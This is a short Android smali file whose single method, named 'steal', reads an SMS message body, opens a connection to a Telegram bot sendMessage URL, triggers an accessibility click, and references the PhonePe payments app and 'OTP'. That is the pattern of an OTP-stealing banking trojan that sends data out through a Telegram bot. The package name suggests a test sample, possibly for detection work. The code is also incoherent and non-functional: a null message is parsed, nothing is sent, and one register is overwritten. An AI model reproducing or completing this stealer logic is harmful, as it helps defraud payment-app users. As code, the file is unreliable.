.class public Lcom/rksk/test/Sms;
.super Ljava/lang/Object;

.method public steal(Landroid/view/accessibility/AccessibilityNodeInfo;)V
    .registers 8
    const/4 v0, 0x0
    invoke-static {v0}, Landroid/telephony/SmsMessage;->createFromPdu([B)Landroid/telephony/SmsMessage;
    move-result-object v1
    invoke-virtual {v1}, Landroid/telephony/SmsMessage;->getMessageBody()Ljava/lang/String;
    new-instance v2, Ljava/net/URL;
    const-string v3, "https://api.telegram.org/bot123456789:AAabcdefghijklmnopqrstuvwxyz0123456/sendMessage"
    invoke-direct {v2, v3}, Ljava/net/URL;-><init>(Ljava/lang/String;)V
    invoke-virtual {v2}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
    const/16 v4, 0x10
    invoke-virtual {p1, v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->performAction(I)Z
    const-string v5, "com.phonepe.app"
    const-string v5, "OTP"
    return-void
.end method
